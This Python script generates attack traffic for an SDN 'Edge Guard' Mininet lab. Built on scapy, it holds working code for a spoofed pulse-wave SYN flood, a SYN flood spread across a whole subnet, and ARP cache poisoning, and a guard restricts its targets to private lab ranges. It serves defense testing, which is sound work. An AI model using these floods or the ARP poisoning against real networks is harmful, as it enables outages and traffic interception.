#!/usr/bin/env python3
"""Attack generators for the Edge Guard lab.

   >>> ISOLATED LAB ONLY <<<
These target the Mininet hosts in topology/edge_guard_topo.py and
nothing else. They refuse to run against an address outside the lab
ranges (10.0.0.0/24 victims, 10.0.2.0/24 attackers). Do not remove that
guard and do not point this at any machine, service, or network you do
not own. It exists to test the SDN Edge Guard defense.

Run from an attacker host inside Mininet, e.g.:
    mininet> bot1 python3 traffic/attacks.py syn-burst 10.0.0.1
    mininet> bot1 python3 traffic/attacks.py carpet 10.0.0.0/24
    mininet> bot1 python3 traffic/attacks.py arp 10.0.0.1 10.0.0.254
"""
import ipaddress
import random
import sys
import time

LAB_NETS = [ipaddress.ip_network("10.0.0.0/24"),
            ipaddress.ip_network("10.0.2.0/24")]


def _assert_lab(target):
    """Hard stop unless the target is inside the lab subnets."""
    try:
        net = ipaddress.ip_network(target, strict=False)
    except ValueError:
        sys.exit("refusing: '%s' is not a valid lab address" % target)
    for lab in LAB_NETS:
        if net.subnet_of(lab) or net == lab:
            return
    sys.exit("refusing: %s is outside the isolated lab ranges %s"
             % (target, [str(n) for n in LAB_NETS]))


def _scapy():
    try:
        from scapy.all import IP, TCP, Ether, ARP, send, sendp  # noqa
        import scapy.all as s
        return s
    except Exception:
        sys.exit("scapy is required: pip install scapy")


def syn_burst(target, bursts=6, burst_s=8, gap_s=12, pps=1500):
    """Pulse-wave SYN flood: short bursts with gaps (DNSBomb-style timing).

    Spoofed source addresses stay inside the lab victim range so the
    source-validation path is exercised without leaving the lab.
    """
    _assert_lab(target)
    s = _scapy()
    for b in range(bursts):
        print("[syn-burst] burst %d/%d" % (b + 1, bursts))
        end = time.time() + burst_s
        while time.time() < end:
            pkts = []
            for _ in range(max(1, pps // 10)):
                src = "10.0.0.%d" % random.randint(2, 254)
                pkt = s.IP(src=src, dst=target) / s.TCP(
                    sport=random.randint(1024, 65535),
                    dport=80, flags="S")
                pkts.append(pkt)
            s.send(pkts, verbose=0)
            time.sleep(0.1)
        time.sleep(gap_s)


def carpet(target_net, duration=40, pps=4000):
    """Carpet bombing: spread SYNs across every host in a /24."""
    _assert_lab(target_net)
    s = _scapy()
    net = ipaddress.ip_network(target_net, strict=False)
    hosts = [str(h) for h in net.hosts()]
    end = time.time() + duration
    print("[carpet] %d dst hosts in %s" % (len(hosts), target_net))
    while time.time() < end:
        pkts = []
        for _ in range(max(1, pps // 10)):
            dst = random.choice(hosts)
            src = "10.0.2.%d" % random.randint(1, 254)
            pkts.append(s.IP(src=src, dst=dst) /
                        s.TCP(sport=random.randint(1024, 65535),
                              dport=80, flags="S"))
        s.send(pkts, verbose=0)
        time.sleep(0.1)


def arp_poison(victim, gateway, duration=30):
    """ARP cache poisoning between two lab hosts (tests the ARP guard)."""
    _assert_lab(victim)
    _assert_lab(gateway)
    s = _scapy()
    end = time.time() + duration
    print("[arp] telling %s that we are %s (and vice versa)" % (victim, gateway))
    while time.time() < end:
        # claim to be the gateway to the victim, and the victim to the gateway
        s.send(s.ARP(op=2, pdst=victim, psrc=gateway), verbose=0)
        s.send(s.ARP(op=2, pdst=gateway, psrc=victim), verbose=0)
        time.sleep(2)


USAGE = "usage: attacks.py {syn-burst|carpet|arp} <target> [arg2]"


def main():
    if len(sys.argv) < 3:
        sys.exit(USAGE)
    cmd, target = sys.argv[1], sys.argv[2]
    if cmd == "syn-burst":
        syn_burst(target)
    elif cmd == "carpet":
        carpet(target)
    elif cmd == "arp":
        if len(sys.argv) < 4:
            sys.exit("arp needs <victim> <gateway>")
        arp_poison(target, sys.argv[3])
    else:
        sys.exit(USAGE)


if __name__ == "__main__":
    main()
